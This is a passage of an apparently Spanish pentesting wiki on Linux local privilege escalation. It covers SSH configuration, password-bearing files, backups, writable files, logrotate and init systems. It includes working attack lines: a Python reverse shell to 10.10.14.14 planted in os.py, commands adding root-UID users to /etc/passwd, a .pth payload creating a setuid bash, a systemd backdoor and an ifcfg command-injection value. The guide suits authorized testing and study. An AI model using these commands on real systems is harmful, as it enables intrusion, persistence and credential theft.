# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Consulta **la máquina Valentine de HTB** para ver un ejemplo.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>PRNG predecible de OpenSSL en Debian - CVE-2008-0166

Las claves generadas con versiones afectadas de OpenSSL de Debian o sus derivados durante el período histórico de vulnerabilidad podrían tener una aleatoriedad predecible; la distribución actual del host o una versión corregida de OpenSSL no permiten determinar cómo se generó una clave antigua. Comprueba la **clave específica** con una lista negra histórica adecuada y verifica su procedencia. El [manual `ssh-vulnkey` de Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) describe cómo comprobar claves públicas y `authorized_keys`, y [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) documenta la corrección de OpenSSL. Una entrada en el archivo `authorized_keys` de una cuenta privilegiada solo es una posible vía de escalada si se puede recuperar la clave privada correspondiente y la política SSH efectiva sigue aceptando esa clave para esa cuenta; una clave de **host** débil no es por sí misma una credencial de inicio de sesión. Sustituye las claves comprometidas y elimina sus autorizaciones antiguas.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Valores de configuración interesantes de SSH

- **PasswordAuthentication:** especifica si se permite la autenticación mediante contraseña. El valor predeterminado de OpenSSH es `yes`; la configuración de la distribución puede sobrescribirlo.
- **PubkeyAuthentication:** especifica si se permite la autenticación mediante clave pública. El valor predeterminado es `yes`.
- **PermitEmptyPasswords**: cuando se permite la autenticación mediante contraseña, especifica si el servidor permite iniciar sesión en cuentas con contraseñas vacías. El valor predeterminado es `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Archivos de control de inicio de sesión

Estos archivos influyen en quién puede iniciar sesión y de qué manera:

- **`/etc/nologin`**: si existe, bloquea los inicios de sesión de usuarios que no sean root y muestra su mensaje.
- **`/etc/securetty`**: restringe los lugares desde los que root puede iniciar sesión (lista de permitidos de TTY).
- **`/etc/motd`**: mensaje que se muestra después de iniciar sesión (puede revelar detalles del entorno o de mantenimiento).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Permitir inicio de sesión como root

Especifica si root puede iniciar sesión mediante SSH. El valor predeterminado de OpenSSH upstream es `prohibit-password`; la configuración de la distribución puede anularlo. Valores posibles:

- `yes`: root puede iniciar sesión con contraseña y clave privada
- `without-password` o `prohibit-password`: root solo puede iniciar sesión con una clave privada
- `forced-commands-only`: root solo puede iniciar sesión con una clave privada y si se especifican las opciones de comandos
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Autoridades de certificación de usuarios SSH de confianza

`TrustedUserCAKeys` indica las claves públicas en las que confía sshd para firmar certificados de **usuario** . Si la clave privada de CA correspondiente puede ser leída por un usuario con menos privilegios, revisa quién puede obtener un certificado y con qué principales de cuenta podría autenticarse. `AuthorizedPrincipalsFile` o `AuthorizedPrincipalsCommand` pueden restringir los nombres aceptados; si no se configura ninguno de los dos, el certificado debe incluir el nombre de la cuenta de destino. `PermitRootLogin prohibit-password` bloquea la autenticación de root mediante contraseña, pero aún puede permitir la autenticación mediante certificado. La exposición de la ruta de una clave por sí sola no demuestra que se pueda acceder: confirma el par de claves pública y privada, las reglas `Match` efectivas, la política de la cuenta, la frase de contraseña de la clave, la revocación y los algoritmos de firma aceptados. No incluyas bytes de claves privadas en la salida de enumeración. Consulta el [manual de configuración del servidor OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

También se puede usar una clave privada de CA **sin que el usuario actual pueda leerla** si una regla de delegación de privilegios permite a ese usuario ejecutar un [firmante de certificados sin restricciones, como `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) con la identidad del propietario de la clave. Relaciona el comando y los argumentos exactos permitidos con el acceso del firmante a la clave, la CA pública en la que confía la configuración efectiva de sshd, el principal aceptado para la cuenta de destino, la validez del certificado y la política de inicio de sesión de esa cuenta. Un comando de firmante delegado o un archivo de CA de confianza por sí solos no demuestran que se pueda acceder a otra cuenta; no firmes un certificado de prueba durante la enumeración pasiva.

Para la ruta independiente de confianza de CA por cuenta, consulta [Confusión en el delimitador del principal del certificado SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Archivo de claves autorizadas

Especifica los archivos que contienen las claves públicas que se pueden usar para la autenticación de usuarios. Puede contener tokens como `%h`, que se sustituirán por el directorio personal. **Puedes indicar rutas absolutas** (que comienzan por `/`) o **rutas relativas al directorio personal del usuario**. Por ejemplo:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Esa configuración indica que, si intentas iniciar sesión con la clave **privada** del usuario «**testusername**», SSH comparará la clave pública de tu clave con las que se encuentran en `/home/testusername/.ssh/authorized_keys` y `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

El reenvío del agente SSH te permite **usar tus claves SSH locales en lugar de dejar las claves** (sin frases de contraseña!) en tu servidor. Así, podrás **conectarte** por SSH **a un host** y, desde allí, **conectarte a otro** host **usando** la **clave** que se encuentra en tu **host inicial**.

Debes configurar esta opción en `$HOME/.ssh.config` así:

```
Host example.com
  ForwardAgent yes
```

Ten en cuenta que, si `Host` es `*` cada vez que el usuario se conecta a una máquina diferente, ese host podrá acceder a las claves (lo que supone un problema de seguridad).

El archivo `/etc/ssh_config` puede **sobrescribir** esta **opción** y permitir o denegar esta configuración.\
El archivo `/etc/sshd_config` puede **permitir** o **denegar** el reenvío de ssh-agent con la palabra clave `AllowAgentForwarding` (el valor predeterminado es permitirlo).

Si descubres que el reenvío del agente está configurado en un entorno, consulta la siguiente página, ya que **quizá puedas aprovecharlo para escalar privilegios**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Archivos interesantes

### <span class="translation-source-anchor" id="profiles-files"></span>Archivos de perfil

El archivo `/etc/profile` y los archivos de `/etc/profile.d/` son **scripts que se ejecutan cuando un usuario inicia un nuevo shell**. Por lo tanto, si puedes **escribir en ellos o modificarlos, puedes escalar privilegios**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Si encuentras algún script de perfil sospechoso, comprueba si contiene **información confidencial**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Archivos passwd/shadow

Según el sistema operativo, los archivos `/etc/passwd` y `/etc/shadow` pueden tener otro nombre o puede haber una copia de seguridad. Por eso, se recomienda **encontrarlos todos** y **comprobar si puedes leerlos** para ver **si contienen hashes** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

En ocasiones, puedes encontrar **hashes de contraseñas** en el archivo `/etc/passwd` (o su equivalente).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Archivo /etc/passwd con permisos de escritura

Primero, genera una contraseña con uno de los siguientes comandos.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Luego, añade el usuario `hacker` y la contraseña generada.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Por ejemplo: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Ahora puedes usar el comando `su` con `hacker:hacker`.

Como alternativa, puedes usar las siguientes líneas para añadir un usuario ficticio sin contraseña.\
ADVERTENCIA: podrías reducir la seguridad actual de la máquina.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NOTA: En las plataformas BSD, `/etc/passwd` se encuentra en `/etc/pwd.db` y `/etc/master.passwd`; además, `/etc/shadow` se renombra a `/etc/spwd.db`.

Deberías comprobar si puedes **escribir en algunos archivos confidenciales**. Por ejemplo, ¿puedes escribir en algún **archivo de configuración de un servicio**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Por ejemplo, si la máquina ejecuta un servidor **Tomcat** y puedes **modificar el archivo de configuración del servicio Tomcat en /etc/systemd/,** puedes modificar las líneas:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Tu puerta trasera se ejecutará la próxima vez que se inicie Tomcat.

### <span class="translation-source-anchor" id="check-folders"></span>Revisa las carpetas

Las siguientes carpetas pueden contener copias de seguridad o información interesante: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (probablemente no podrás leer la última, pero inténtalo).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Archivos en ubicaciones inusuales o de los que seas propietario

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Archivos modificados en los últimos mins

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Archivos de bases de datos SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

En las bases de datos de aplicaciones legibles, inspecciona los nombres de tablas y columnas en busca de nombres de usuario y hashes de contraseñas. Encontrar un hash, recuperar su contraseña y demostrar que se reutiliza en una cuenta local son pasos distintos; una cadena hexadecimal genérica de 32 caracteres no basta para inferir que es MD5 ni que permite acceder a una cuenta.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_archivos history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Si un historial de shell legible contiene un comando `sudo` seguido de una línea breve que parece una contraseña, inspecciona manualmente las líneas circundantes. Una contraseña introducida en el indicador normal de `sudo` no se guarda en el historial del shell; una línea posterior solo podría ser una entrada accidental en el shell, no una prueba de que sea una contraseña válida. El marcador `.sudo_as_admin_successful` registra un uso anterior, no la autorización actual.

### <span class="translation-source-anchor" id="hidden-files"></span>Archivos ocultos

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Scripts/binarios en PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Archivos web**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Copias de seguridad**

Inspecciona los archivos legibles dentro de los directorios de copias de seguridad, así como los archivos cuyos **nombres** contienen `backup`: un archivo comprimido con un nombre opaco o una extensión cifrada aún puede exponer datos antiguos de la aplicación. Un archivo comprimido cifrado es solo un posible punto de exposición. La recuperación de la contraseña, la inspección de su contenido, la recuperación de un hash de aplicación y la reutilización de esa contraseña en una cuenta Unix son pasos distintos que deben verificarse; un hash en un archivo comprimido no demuestra que se pueda iniciar sesión localmente.

Las copias de seguridad legibles de máquinas virtuales merecen la misma revisión. Una configuración `.vbox` de VirtualBox puede identificar las imágenes `.vdi` adjuntas y contener metadatos de claves de disco cifradas; [VirtualBox documenta que la clave de datos cifrada se almacena en la configuración de la máquina virtual](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Es necesario poder acceder tanto a la configuración como a la imagen para revisar el disco sin conexión. Un volumen invitado puede tener su propia [capa de cifrado LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), que requiere una clave distinta. Incluso después de un descifrado autorizado, los scripts o archivos de configuración antiguos pueden contener una contraseña; confirma que la credencial siga vigente para una cuenta del host y que su política efectiva de `sudo` permita ejecutar un comando con privilegios antes de considerarlo una escalada local. Inventaría las rutas y los permisos sin copiar, descifrar ni montar imágenes durante la enumeración pasiva.

Al inspeccionar un archivo comprimido legible, enumera los nombres de sus elementos antes de extraer nada: puede contener archivos de autenticación ocultos, material con códigos de recuperación o claves SSH, aunque las copias activas estén protegidas. Los nombres de archivo solo apuntan a una posible pista; verifica el material y cualquier reutilización de cuentas por separado.

Da prioridad a los **archivos comprimidos legibles propiedad de otro usuario** en los directorios de copias de seguridad, especialmente los que pertenecen a root y aquellos a los que se puede acceder mediante la pertenencia a un grupo. Un archivo comprimido antiguo puede contener una configuración o un secreto de autenticación aunque la copia activa esté protegida. En una interfaz local para copias de seguridad, como [Backrest](https://garethgeorge.github.io/backrest/), comprueba la cuenta efectiva del servicio y si un usuario con menos privilegios puede leer su configuración o autenticarse en la interfaz. Sus [hooks](https://garethgeorge.github.io/backrest/docs/hooks) y su [interfaz de comandos de restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) pueden operar con los privilegios de acceso a archivos y de ejecución de comandos del daemon; un listener de loopback por sí solo no determina el impacto. La `passwordBcrypt` de Backrest es un hash bcrypt codificado en base64 en su [código de autenticación](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), no una contraseña en texto plano. Confirma la identidad del servicio, que las credenciales sean válidas y que haya acceso al plan o repositorio pertinente antes de considerar un archivo o una interfaz expuestos como un límite de privilegios.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Archivos conocidos que contienen contraseñas

Lee el código de [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); busca **varios archivos posibles que podrían contener contraseñas**.\
**Otra herramienta interesante** que puedes usar para ello es [**LaZagne**](https://github.com/AlessandroZ/LaZagne), una aplicación de código abierto que se utiliza para recuperar muchas contraseñas almacenadas en un equipo local con Windows, Linux y Mac.

Si se puede leer `/etc/guacamole/guacamole.properties`, revisa sus ajustes de conexión a bases de datos `mysql-*`, `postgresql-*` o `sqlserver-*`. Si la cuenta tiene autorización para leer las tablas JDBC de Guacamole, `guacamole_connection_parameter` podría contener valores guardados de `username`, `password`, `private-key` o `passphrase` de SSH. Empieza por los ID de conexión y los nombres de los parámetros; después, inspecciona solo las filas pertinentes. Un valor guardado podría ser un token dinámico o una referencia a un almacén, en lugar de un secreto reutilizable. Consulta el [esquema JDBC de Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) y los [parámetros de conexión SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

El [gestor de contraseñas pswm](https://github.com/Julynx/pswm#usage) guarda de forma predeterminada una bóveda cifrada en `~/.local/share/pswm/pswm`. Si la bóveda de otro usuario está visible, comprueba quién es su propietario y si tu cuenta realmente puede leerla. La ruta de la bóveda por sí sola no revela credenciales; recuperar su contraseña maestra, encontrar una contraseña de cuenta reutilizable y confirmar los privilegios de esa cuenta son pasos distintos.

La [base de datos predeterminada de Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) es `~/.passpie/`, con un anillo de claves `.keys` y archivos de credenciales cifrados `.pass` dentro de directorios de grupo. Un directorio de base de datos visible solo indica una posible ruta: confirma que tienes acceso a la clave y a la entrada cifrada pertinente, si se requiere una frase de contraseña maestra y si la credencial recuperada pertenece a una cuenta con más privilegios. Passpie también admite [rutas de bases de datos personalizadas](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), por lo que la ruta predeterminada no es exhaustiva. La enumeración automatizada debería listar metadatos sin exportar credenciales ni mostrar material de claves.

### <span class="translation-source-anchor" id="logs"></span>Registros

Si puedes leer los registros, quizá encuentres **información interesante o confidencial en ellos**. Cuanto más extraño sea el registro, más interesante será (probablemente).\
Además, algunos "**mal**" configurados (¿con puerta trasera?) **registros de auditoría** pueden permitirte **registrar contraseñas** dentro de los registros de auditoría, como se explica en esta publicación: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Para **leer los registros, el grupo** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) será de gran ayuda.

### <span class="translation-source-anchor" id="shell-files"></span>Archivos de shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Búsqueda de credenciales genéricas/expresiones regulares

También deberías buscar archivos que contengan la palabra «**password**» en su **nombre** o en el **contenido**, y buscar también direcciones IP, correos electrónicos o expresiones regulares de hashes en los registros.\
No voy a explicar aquí cómo hacer todo esto, pero si te interesa puedes consultar las últimas comprobaciones que realiza [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Archivos con permisos de escritura

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Secuestro de bibliotecas de Python

Si sabes **dónde** se ejecutará un script de Python y **puedes escribir en** esa carpeta o **modificar las bibliotecas de Python**, puedes modificar la biblioteca del sistema operativo y añadirle una puerta trasera (si puedes escribir en la ubicación donde se ejecutará el script de Python, copia y pega la biblioteca os.py).

Para **añadir una puerta trasera a la biblioteca** , solo tienes que agregar al final de la biblioteca os.py la siguiente línea (cambia la IP y el PUERTO):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Archivo `.pth` con permisos de escritura procesado por `site.addsitedir()`

No trates `site.addsitedir(DIR)` como si fuera equivalente a `sys.path.append(DIR)`. También procesa todos los archivos `*.pth` de `DIR`. Las líneas que empiezan por `import` seguido de un espacio o una tabulación se ejecutan como código Python. En cambio, las líneas de ruta se resuelven en relación con el directorio del sitio y solo se agregan si existen.<sup>[[38]](#references)</sup>

Esto se convierte en una escalada de privilegios cuando un programa de Python permitido por sudo o con otros privilegios llama a `site.addsitedir()` en un directorio en el que el usuario actual o uno de sus grupos puede escribir. El código de `.pth` se ejecuta mientras el programa privilegiado configura su ruta de importación, antes de que se ejecute su acción normal.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

El contenido ejecutable de `.pth` debe caber en una sola línea, pero los puntos y coma permiten incluir varias instrucciones. Por ejemplo, una ruta de ejecución con privilegios de root puede crear una copia de Bash con setuid; invoca Bash con `-p` para que conserve su ID efectivo.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

La opción `-S` solo desactiva la inicialización automática de `site` de Python. No protege un programa que importe explícitamente `site` y llame a `site.addsitedir()`. Elimina las rutas de importación privilegiadas que puedan modificar los atacantes y exige que el directorio y sus archivos `.pth` sean propiedad exclusiva del administrador con privilegios y que solo este pueda escribir en ellos.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Explotación de logrotate

Un trabajo de `logrotate` con privilegios puede crear una vía para escribir archivos entre usuarios cuando rota efectivamente un registro situado en un directorio que un usuario con menos privilegios puede reemplazar o redirigir durante la rotación. Que un registro permita escritura por sí solo es solo un indicio. Confirma la regla activa exacta y sus directivas `create`, `olddir` y `su`; la identidad efectiva del planificador; los permisos de escritura y búsqueda en el directorio padre del registro; y si la compilación y la política instaladas permiten cambiar el destino. Además, para que la escritura en un archivo de inicio se convierta en ejecución de comandos, un shell privilegiado posterior debe cargar el archivo resultante. Inspecciona la programación, la regla, la versión y el empaquetado, y los metadatos de la ruta, sin activar una rotación ni intentar aprovechar la condición de carrera.

> [!TIP]
> No consideres `3.18.0` ni ninguna cadena de versión, por sí sola, como un límite que determine si es explotable. El [registro de cambios del proyecto original](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) documenta mejoras en la protección de directorios y enlaces simbólicos en varias versiones, y las distribuciones pueden aplicar retroactivamente las correcciones. El [manual del proyecto original](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) recomienda `su` cuando root rota registros en directorios controlados por usuarios sin privilegios; verifica la regla efectiva y el comportamiento real.

Puedes encontrar información más detallada sobre la vulnerabilidad en esta página: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Puedes explotar esta vulnerabilidad con [**logrotten**](https://github.com/whotwagner/logrotten).

Esta vulnerabilidad es muy similar a [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(registros de nginx),** así que, siempre que descubras que puedes modificar registros, comprueba quién los administra y si puedes escalar privilegios sustituyéndolos por enlaces simbólicos.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Referencia de la vulnerabilidad:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Un archivo `ifcfg-*` es un indicio que conviene investigar cuando un usuario con menos privilegios puede crearlo o modificarlo **y** una ruta privilegiada de activación de red lee ese archivo exacto. Confirma los permisos efectivos del archivo y del directorio, la interfaz seleccionada, la implementación instalada de `ifup`/`ifdown` y quién la invoca. Un archivo con permisos de escritura, por sí solo, no provoca la ejecución. [La guía de redes de RHEL 7 de Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) distingue los scripts de red heredados de NetworkManager: este último no activa por sí mismo los primeros. [La documentación de RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) indica que sus comandos `ifup`/`ifdown` predeterminados usan NetworkManager, mientras que el paquete heredado opcional proporciona scripts de shell.

En un sistema que realmente utilice scripts heredados con privilegios, una asignación `ifcfg-*` sin comillas y cargada como código de shell, como `NAME=`, puede atravesar un límite de ejecución de código. Verifica el analizador, el valor y la ruta de activación exactos; no des por sentado que se interpreta como shell basándote en el nombre del archivo o en la presencia de NetworkManager. Un envoltorio permitido por sudo que escribe la entrada del usuario en un archivo `ifcfg-*` y luego llama al `ifup` heredado ofrece otra vía para atravesar este límite, incluso cuando el usuario no puede editar directamente el archivo.

Por ejemplo: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Observa el espacio en blanco entre Network y /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd y rc.d**

El directorio `/etc/init.d` alberga **scripts** para System V init (SysVinit), el **sistema clásico de gestión de servicios de Linux**. Incluye scripts para `start`, `stop`, `restart` y, a veces, `reload` servicios. Se pueden ejecutar directamente o mediante enlaces simbólicos ubicados en `/etc/rc?.d/`. En los sistemas Red Hat, una ruta alternativa es `/etc/rc.d/init.d`.

Por otro lado, `/etc/init` está asociado con **Upstart**, un sistema más reciente de **gestión de servicios** introducido por Ubuntu, que utiliza archivos de configuración para administrar servicios. A pesar de la transición a Upstart, los scripts de SysVinit siguen utilizándose junto con las configuraciones de Upstart gracias a una capa de compatibilidad de Upstart.

**systemd** surge como un gestor moderno de inicialización y servicios, con funciones avanzadas como el inicio de demonios bajo demanda, la gestión del montaje automático y las instantáneas del estado del sistema. Organiza los archivos en `/usr/lib/systemd/` para los paquetes de distribución y en `/etc/systemd/system/` para las modificaciones de los administradores, lo que simplifica la administración del sistema.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Otros trucos

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Escalada de privilegios mediante NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Salir de shells restringidas


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Frameworks de rooting de Android: abuso del canal del administrador

Los frameworks de rooting de Android suelen interceptar una llamada al sistema para exponer funciones privilegiadas del kernel a un administrador en espacio de usuario. Una autenticación débil del administrador (p. ej., comprobaciones de firma basadas en el orden de los descriptores de archivo o esquemas de contraseñas deficientes) puede permitir que una aplicación local suplante al administrador y escale a root en dispositivos que ya tienen rooting. Aquí encontrarás más información y detalles sobre la explotación:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>LPE mediante el descubrimiento de servicios de VMware Tools (CWE-426) a través de exec basado en expresiones regulares (CVE-2025-41244)

El descubrimiento de servicios mediante expresiones regulares en VMware Tools/Aria Operations puede extraer una ruta binaria de las líneas de comandos de los procesos y ejecutarla con -v en un contexto privilegiado. Los patrones permisivos (p. ej., que usan \S) pueden coincidir con procesos de escucha preparados por un atacante en ubicaciones con permisos de escritura (p. ej., /tmp/httpd), lo que lleva a la ejecución como root (CWE-426, ruta de búsqueda no confiable).<sup>[[27]](#references)</sup>

Aquí encontrarás más información y un patrón generalizado aplicable a otras pilas de descubrimiento y supervisión:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Protecciones de seguridad del kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Más ayuda

[Binarios estáticos de impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Herramientas de escalada de privilegios en Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**La mejor herramienta para buscar vectores de escalada local de privilegios en Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

